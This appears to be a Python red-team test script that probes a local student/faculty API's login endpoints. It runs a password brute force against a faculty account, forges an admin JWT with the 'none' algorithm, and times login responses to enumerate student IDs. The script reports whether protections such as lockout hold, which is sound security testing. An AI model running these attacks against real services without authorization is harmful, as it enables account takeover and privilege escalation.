import asyncio
import aiohttp
import json
import jwt
from datetime import datetime, timedelta, timezone
from colorama import init, Fore, Style

init(autoreset=True)

BASE_URL = "http://localhost:8000/api/v1"

# We will grab these from the running server by creating a test account if possible,
# or we'll brute force using known default accounts if available.
test_prn = "REDTEAM001"
test_pass = "RedTeam!2026"
device_uuid = "redteam-device-uuid"

async def create_test_student():
    """Since this is a read-only test on the real system, we'll try to use a known student,
    or assume an admin account is available to create one. For this script, we'll assume
    we can attempt brute force against a known generic PRN (like 20230001)."""
    pass

async def test_brute_force():
    print(f"\n{Fore.YELLOW}--- Running Password Brute Force Attack ---{Style.RESET_ALL}")
    
    # Let's try to hit the rate limit or lockout policy on a faculty account
    faculty_code = "FAC001" # Target faculty
    
    passwords = ["12345678", "password", "changeme", "admin123", "Faculty!123", "wrongpass1", "wrongpass2"]
    
    async with aiohttp.ClientSession() as session:
        for i, pwd in enumerate(passwords):
            payload = {
                "faculty_code": faculty_code,
                "password": pwd
            }
            async with session.post(f"{BASE_URL}/auth/faculty/login", json=payload) as response:
                status = response.status
                text = await response.text()
                
                print(f"Attempt {i+1}: pwd={pwd} -> Status: {status}")
                if status == 429:
                    print(f"{Fore.GREEN}Rate limit hit! Protection active.{Style.RESET_ALL}")
                elif "lockout" in text.lower() or status == 403:
                    print(f"{Fore.GREEN}Account lockout triggered! Protection active.{Style.RESET_ALL}")
                    break
                elif status == 200:
                    print(f"{Fore.RED}VULNERABILITY: Successfully logged in!{Style.RESET_ALL}")
                    return True
                
    return False

async def test_jwt_forgery():
    print(f"\n{Fore.YELLOW}--- Running JWT Forgery & Alg Confusion Attack ---{Style.RESET_ALL}")
    
    # 1. Forge a token using "none" algorithm
    payload = {
        "sub": "00000000-0000-0000-0000-000000000001", # fake admin ID
        "role": "ADMIN",
        "exp": int((datetime.now(timezone.utc) + timedelta(hours=1)).timestamp())
    }
    
    try:
        none_token = jwt.encode(payload, "", algorithm="none")
        print(f"Forged 'none' token: {none_token[:30]}...")
    except Exception as e:
        # PyJWT might block 'none' algorithm generation now.
        # We can construct it manually.
        header = '{"alg":"none","typ":"JWT"}'
        payload_str = json.dumps(payload)
        import base64
        def b64url(s):
            return base64.urlsafe_b64encode(s.encode()).decode().rstrip('=')
        none_token = f"{b64url(header)}.{b64url(payload_str)}."
    
    headers = {"Authorization": f"Bearer {none_token}"}
    
    async with aiohttp.ClientSession() as session:
        async with session.get(f"{BASE_URL}/auth/me", headers=headers) as response:
            status = response.status
            text = await response.text()
            if status == 401:
                print(f"{Fore.GREEN}'none' algorithm attack blocked. (401){Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}VULNERABILITY: 'none' algorithm accepted! Status: {status}{Style.RESET_ALL}")
                print(f"Response: {text}")

async def test_user_enumeration():
    print(f"\n{Fore.YELLOW}--- Running User Enumeration Attack ---{Style.RESET_ALL}")
    # Testing if response differences reveal whether a PRN exists
    
    prns_to_test = ["VALID_PRN_PLACEHOLDER", "NONEXISTENT_99999"]
    # We will just test generic format
    prns = ["20230001", "99999999"]
    
    async with aiohttp.ClientSession() as session:
        for prn in prns:
            payload = {
                "prn": prn,
                "password": "WrongPassword123!",
                "device_uuid": "enumerator-device",
                "platform": "android"
            }
            start_time = datetime.now()
            async with session.post(f"{BASE_URL}/auth/student/login", json=payload) as response:
                end_time = datetime.now()
                status = response.status
                text = await response.text()
                time_diff = (end_time - start_time).total_seconds()
                
                print(f"PRN: {prn} | Status: {status} | Time: {time_diff:.3f}s | Response: {text}")

async def main():
    print(f"{Fore.CYAN}Starting Phase 1 Authentication Attacks...{Style.RESET_ALL}")
    await test_brute_force()
    await test_jwt_forgery()
    await test_user_enumeration()
    print(f"{Fore.CYAN}Phase 1 Attacks Complete.{Style.RESET_ALL}")

if __name__ == "__main__":
    asyncio.run(main())
